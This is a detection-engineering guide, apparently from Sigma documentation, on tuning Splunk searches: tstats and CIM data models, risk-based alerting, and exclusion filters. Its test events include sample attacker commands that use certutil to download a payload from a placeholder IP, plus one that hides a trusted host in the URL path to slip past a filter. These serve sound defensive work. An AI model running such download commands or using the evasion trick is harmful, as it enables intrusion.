---
icon: splunk
title: Hunting and tuning
description: Search data models, score risk, and tune Splunk detections without editing rules.
badges: ["tstats", "RBA", "filters", "savedsearches"]
---

You'll likely reach the same point a few months after you start converting Sigma rules into Splunk. The searches work, but they're slow, your alert queue is full of repeats, and the exclusions are scattered: some in the search, some in a lookup someone edited last year, and some in a throttle setting added for reasons your team has forgotten.

This page picks up where the [Splunk guide](/docs/splunk) leaves off, once you've converted, scheduled and shipped your rules. It takes you through the changes in the order you're best off making them. Data models and `tstats` make your searches fast enough to run often and hunt over long windows. Risk-based alerting changes what an alert is, so you can keep noisy behaviour rules. Lookups and Sigma filters then hold your exclusions, each for a different kind of fact, and Splunk's own detection content shows you what a finished rule looks like.

## Data models and tstats

A plain Splunk search reads raw events from the index and extracts fields at search time. You get flexibility, but a rule with `Image|endswith` becomes a leading wildcard, so Splunk has to read every event in the window to evaluate it. On a busy endpoint index, your search scheduled every 15 minutes can end up running for several of them.

The [Common Information Model](https://docs.splunk.com/Documentation/CIM/latest/User/Overview) (CIM) solves this in two steps. Add-ons map each vendor's fields onto shared names, so [Sysmon](/docs/sources)'s `Image` and the path field of your EDR (endpoint detection and response) both become `Processes.process_path` in the `Endpoint` data model. [Data model acceleration](https://docs.splunk.com/Documentation/Splunk/latest/Knowledge/Acceleratedatamodels) then builds summaries of those fields in the background. When you run `tstats`, it searches the summaries instead of the raw events, which is usually much faster.

The [Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk) gives you this in two parts that work together: the `splunk_cim` [pipeline](/docs/pipelines) renames Sigma fields to data model fields, and the `data_model` output format wraps the result in a `tstats` search. The live editor on this site shows the default format, so the next snippet is what you get from `sigma convert -t splunk -p splunk_cim -f data_model` for a certutil rule, with line breaks added for reading.

```spl [sigma-cli output, data_model format]
| tstats summariesonly=false allow_old_summaries=true fillnull_value="null"
    count min(_time) as firstTime max(_time) as lastTime
    from datamodel=Endpoint.Processes
    where Processes.process_path="*\\certutil.exe" Processes.process="*urlcache*"
    by Processes.process Processes.dest Processes.process_current_directory
       Processes.process_path Processes.process_integrity_level
       Processes.original_file_name Processes.parent_process
       Processes.parent_process_path Processes.parent_process_guid
       Processes.parent_process_id Processes.process_guid Processes.process_id
       Processes.user
| `drop_dm_object_name(Processes)`
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(firstTime)
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(lastTime)
```

The `by` clause lists every field the pipeline knows for process creation, so you get one row per distinct command line. `summariesonly=false` tells `tstats` to read raw events for any time range that acceleration hasn't summarised yet, which is slower but complete. You should pass `-O summariesonly=true` only when you need the speed more and your scheduled window ends a few minutes in the past, so the summaries have caught up.

> [!FIELD] Splunk Threat Research, 2024
> Splunk's own content routes this choice through a [`summariesonly_config` macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml), added in June 2024, whose shipped value is `false`. The vendor that wrote `tstats` chose completeness by default. A detection that misses the newest ten minutes of data is the kind of gap that goes unnoticed until an incident review.

## Fields outside the data model

The data model is a fixed schema, and the `Endpoint.Processes` dataset has no field for a file's description, its company name or its hashes as Sysmon writes them. The `splunk_cim` pipeline refuses any Sigma field it can't map, so your conversion fails loudly instead of giving you a search that can't match.

The rule below hunts for a renamed copy of certutil by checking both the PE header's original file name and its description. Switch the target menu between `splunk` and `splunk@splunk_cim` and compare the results.

```sigma live targets="splunk,splunk@splunk_cim" focus="8-10"
title: Renamed certutil downloads a file
id: 0b7c2e5a-4f1d-4b8e-9c3a-6d2e1f0a9b84
logsource:
  product: windows
  category: process_creation
detection:
  selection_pe:
    - OriginalFileName: 'CertUtil.exe'
    - Description: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains: 'urlcache'
  filter_main_name:
    Image|endswith: '\certutil.exe'
  condition: all of selection_* and not filter_main_name
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with a renamed copy of certutil", "Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "The real certutil in System32 downloads a file under its own name", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "A renamed copy of certutil hashes a file without downloading anything", "Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -hashfile a.exe SHA256"}
]
```

The plain `splunk` target converts both branches. The `splunk_cim` target stops with an error that lists the fields it supports for process creation, and `Description` isn't among them. If you delete the `Description` line, the CIM conversion succeeds, because `OriginalFileName` maps to `Processes.original_file_name`.

You want that error, as it forces you to decide per rule. You keep rules that depend on Sysmon-only fields as raw searches against the Sysmon index, and move rules that use common process fields to `tstats`, where they also cover every EDR (endpoint detection and response) product that feeds your data model.

> [!WARNING] Regular expressions run after tstats
> You can't put a `|re` modifier inside a `tstats` `where` clause. The backend moves it to a `| regex` command after `tstats`, so the summaries return every row that matches the other conditions first. If your rule's only strong condition is a regular expression, you get no speed from the data model.

## Hunting in Splunk

SigmaHQ keeps broad rules that were not meant to alert in [`rules-threat-hunting/`](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting). You can convert them, run them over 30 days, and read the results as a list of leads rather than a queue, and the data model makes that affordable.

Splunk is at its best in a hunt when you stack. A converted Sigma rule tells you which events match, but your hunt needs to know which matches are rare, so you add the aggregation yourself after the converted search. The hand-written query below counts how many hosts ran each parent and child pair over the hunt window.

```spl [hand-written hunt]
| tstats summariesonly=true count dc(Processes.dest) as hosts
    from datamodel=Endpoint.Processes
    where Processes.process_name IN ("certutil.exe", "mshta.exe", "rundll32.exe")
    by Processes.parent_process_name Processes.process_name
| where hosts < 3
| sort hosts
```

You should start reading at the pairs seen on one or two hosts. A pair that runs on 4,000 hosts every day is either a management tool or an outbreak, and you'll know which within a minute. When your hunt finds something real, write the narrow version back into Sigma as a rule, so the finding becomes a detection on every backend you run.

## Risk-based alerting

The traditional SOC (security operations centre) model raises an alert every time one of your rules matches. That works when your rules are precise, but behaviour rules such as "certutil downloaded a file" or "net.exe listed domain admins" match benign activity every day, so you either tune them until they miss real attacks or leave them noisy until your analysts stop reading them.

[Risk-based alerting](https://github.com/splunk/rba) (RBA) in Enterprise Security gets you out of that trade-off. Each of your rules writes a scored risk event, tied to a risk object such as a host or user, into a risk index, and a single one doesn't page anyone. A separate risk incident rule fires when one object collects enough risk, or enough different rules, in a time window, so five weak signals on one laptop in an hour reach you as one alert with the whole story attached. Enterprise Security 8 renamed the pieces: risk events are now [intermediate findings](https://help.splunk.com/en/splunk-enterprise-security-8/administer/8.0/findings) and notables are findings.

RBA changes how you tune, too. You stop asking whether a rule is precise enough to page someone and start asking whether the behaviour deserves points, which lets you keep rules that are too noisy to alert on and still use their signal. [Weak signals](/docs/method/weak-signals) covers the method in general. Sigma has no field for a risk score, so you define the mapping yourself. A workable start is to take the bands that Splunk's [contentctl](https://github.com/splunk/contentctl) uses to derive severity from a score and read them in reverse.

| Sigma `level` | Risk score | Treatment |
|---|---|---|
| `informational` | 0 to 20 | Risk only, often not worth writing |
| `low` | 21 to 40 | Risk only |
| `medium` | 41 to 60 | Risk only, the bulk of behaviour rules |
| `high` | 61 to 80 | Risk, and a finding if it fires alone |
| `critical` | 81 to 100 | Finding immediately |

The backend's `savedsearches` format writes your search, and you add the risk action as a second layer. The stanza below is hand-written in the shape that contentctl generates for ESCU detections, with a risk object for the host and user and a threat object for the command line.

```ini [savedsearches.conf (hand-written)]
[Certutil download]
action.risk = 1
action.risk.param._risk_message = certutil downloaded a file on $dest$ as $user$
action.risk.param._risk = [{"risk_object_field": "dest", "risk_object_type": "system", "risk_score": 50}, {"risk_object_field": "user", "risk_object_type": "user", "risk_score": 50}, {"threat_object_field": "process", "threat_object_type": "process"}]
```

> [!FIELD] Splunk Threat Research, 2023
> ESCU's risk incident rule [Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml) fires when four or more distinct rules hit one host. Its notes say a count of four or five was "decent in a lab" and may need raising in production. Even the authors treat the threshold as a starting point, so measure yours against a month of your own risk index.

One noisy rule can still push an object over the threshold on its own by firing a hundred times. The [RBA community repository](https://github.com/splunk/rba) collects searches that cap how much score one source can contribute, and you should adopt one of them, or count distinct rules rather than sum scores, before you trust the incident rule.

The same reasoning decides where [throttling](/docs/splunk#throttle-per-host) goes. You should throttle the risk incident rule per entity and leave the risk rules unthrottled, as repetition is exactly what the incident rule is there to judge and a throttled risk rule hides it from you.

> [!TIP] Stop the sliding-window repeats
> A risk incident rule reads a rolling window, so the same host fires again as each new risk event arrives and again as old ones age out, and two incident rules can fire on the same events. Throttling can't tell a new story from a repeat. The RBA community's [deduplication method](https://github.com/splunk/rba/blob/main/docs/searches/deduplicate_notables.md) runs a search every 5 to 30 minutes over about 30 days of findings, records per entity why it chose `alert=yes` or `alert=no` in a lookup, and only lets a finding through when something about that entity has changed since the last one. You also get an audit trail of every suppressed repeat.

> [!TIP] Score threat objects by rarity
> A command line seen on one laptop this week deserves more points than one seen on 400 servers. The [threat object prevalence](https://github.com/splunk/rba/blob/main/docs/searches/threat_object_prevalence.md) search runs `| from datamodel Risk.All_Risk` over at least 7 days and counts users, hosts and rules per threat object, so your incident rule can weight rare objects up and fleet-wide ones down without editing a single Sigma rule.

## Lookups or Sigma filters

Every exclusion needs a home, and Splunk offers two. A lookup is a CSV or KV store table that a search consults at run time, while a [Sigma filter](/docs/pipelines/filters) is a YAML file that the converter merges into the query. You'll hear teams argue about which to use, and both sides are right, as they suit different kinds of facts.

You'll want lookups for facts about your environment that change often and that someone else owns, such as the list of vulnerability scanners, the jump hosts or the VIP users. Your asset team updates them without touching detection code, and every rule that consults the lookup picks up the change at once. ESCU builds this in, since every detection ends in a filter macro whose shipped definition is `search *`, and that macro is where your lookup goes.

You're better off with Sigma filters for exceptions that belong to one rule. "The software deployment agent runs certutil against our package server" is a fact about that rule's [false positives](/docs/first-rule#prove-it-with-events), so keep it next to the rule in Git, review it in the same pull request and convert it to every backend you run. A lookup edited in the Splunk UI has no review and no history, which makes it the easiest place for an exclusion to widen without anyone noticing.

The rule below catches certutil downloads, and you've added a filter for the deployment agent, which fetches packages from `pkg.contoso.com`. Look at the filter tab and the events.

```sigma live tutorial targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\Users\\Public\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\Users\\Public\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\CCM\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\Windows\\ccmcache\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\Temp\\a.msi SHA256"}
]
```
```yaml filter focus="9-10"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    CommandLine|contains: 'pkg.contoso.com'
  condition: not selection
```

The deployment agent stops alerting, but neither does the second attack, because the attacker put `pkg.contoso.com` in the path of their own URL and your filter accepted it. If an attacker controls a value, such as a URL, a file name or a command-line argument, they can make it contain the string you exclude.

Before reading on, try to fix the filter so that the deployment agent stays quiet and both attacks fire. Look for a field in the agent's event that the attacker's command line cannot change, and anchor the URL so it must start with the package server.

## The fixed filter

You fix it by tying the exclusion to two facts at once. The parent process must be the deployment agent, which an attacker in a `cmd.exe` session cannot fake without much more work, and the URL must start with the package server's scheme and host, so the host name cannot appear later in someone else's URL.

```sigma live targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\Users\\Public\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\Users\\Public\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\CCM\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\Windows\\ccmcache\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\Temp\\a.msi SHA256"}
]
```
```yaml filter focus="9-11"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    ParentImage|endswith: '\CCM\CcmExec.exe'
    CommandLine|contains: ' https://pkg.contoso.com/'
  condition: not selection
```

All four events now behave as expected. You need the leading space in `' https://pkg.contoso.com/'`, as it requires the URL to begin as its own argument, so `http://203.0.113.7/pkg.contoso.com/` doesn't satisfy it. If you switch to `splunk@splunk_cim`, the same filter becomes `Processes.parent_process_path` and `Processes.process` terms inside the data model search.

## Learning from ESCU

Splunk's [security_content](https://github.com/splunk/security_content) repository, shipped as ESCU (Enterprise Security Content Update), is the best reference you'll find for what a finished Splunk detection looks like. It uses its own YAML with SPL rather than Sigma, but the two overlap, and the ESCU rule [Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml) even lists SigmaHQ maintainer Nasreddine Bencherchali among its authors. Most ESCU detections share one shape.

```spl [ESCU pattern]
| tstats `security_content_summariesonly` count min(_time) as firstTime
    from datamodel=Endpoint.Processes
    where Processes.process_name="certutil.exe" Processes.process="*urlcache*"
    by Processes.dest Processes.user Processes.process
| `drop_dm_object_name(Processes)`
| `certutil_download_filter`
```

You'll want to copy four habits from that repository into your own Sigma workflow. Every detection has a `type`, where `TTP` rules create findings, `Anomaly` rules only add risk, `Hunting` rules are run by hand and `Correlation` rules read the risk index. Every search ends in its own `_filter` macro, so your local allow-lists survive a content update. Every detection lists `drilldown_searches` for whoever triages it, and every one has a `tests` section that replays recorded attack data from [splunk/attack_data](https://github.com/splunk/attack_data).

When you convert a Sigma rule for Splunk, look up the ESCU detection for the same technique, compare its `where` clause with yours, and borrow its risk objects and drilldowns. The ESCU certutil rule also matches `-verifyctl` and requires `-f` with `-urlcache`, a tuning choice you should test against your own data.

> [!FIELD] Microsoft Threat Intelligence, 2023
> Microsoft [reported](https://www.microsoft.com/en-us/security/blog/2023/05/24/volt-typhoon-targets-us-critical-infrastructure-with-living-off-the-land-techniques/) that Volt Typhoon relied almost exclusively on living-off-the-land techniques. In December 2026, 25 of the 46 detections in Splunk's [Volt Typhoon analytic story](https://github.com/splunk/security_content/blob/develop/stories/volt_typhoon.yml) searched `Endpoint.Processes`, so without process creation data in the data model more than half the story cannot run.

## References

- [pySigma Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk)
- [Splunk CIM overview](https://docs.splunk.com/Documentation/CIM/latest/User/Overview)
- [Splunk: Accelerate data models](https://docs.splunk.com/Documentation/Splunk/latest/Knowledge/Acceleratedatamodels)
- [Splunk RBA community repository](https://github.com/splunk/rba)
- [Splunk ES 8: Findings and intermediate findings](https://help.splunk.com/en/splunk-enterprise-security-8/administer/8.0/findings)
- [Splunk contentctl](https://github.com/splunk/contentctl)
- [Splunk security_content (ESCU)](https://github.com/splunk/security_content)
- [ESCU: Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml)
- [ESCU: Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml)
- [ESCU: summariesonly_config macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml)
- [splunk/attack_data](https://github.com/splunk/attack_data)
- [SigmaHQ threat hunting rules](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting)
- [Microsoft: Volt Typhoon targets US critical infrastructure](https://www.microsoft.com/en-us/security/blog/2023/05/24/volt-typhoon-targets-us-critical-infrastructure-with-living-off-the-land-techniques/)
- [Splunk: Volt Typhoon analytic story](https://github.com/splunk/security_content/blob/develop/stories/volt_typhoon.yml)
- [Sigma filters](/docs/pipelines/filters)
- [Splunk RBA community: Deduplicate notable events](https://github.com/splunk/rba/blob/main/docs/searches/deduplicate_notables.md)
- [Splunk RBA community: Threat object prevalence](https://github.com/splunk/rba/blob/main/docs/searches/threat_object_prevalence.md)
- [Splunk RBA community: Limit score stacking](https://github.com/splunk/rba/blob/main/docs/searches/limit_score_stacking.md)
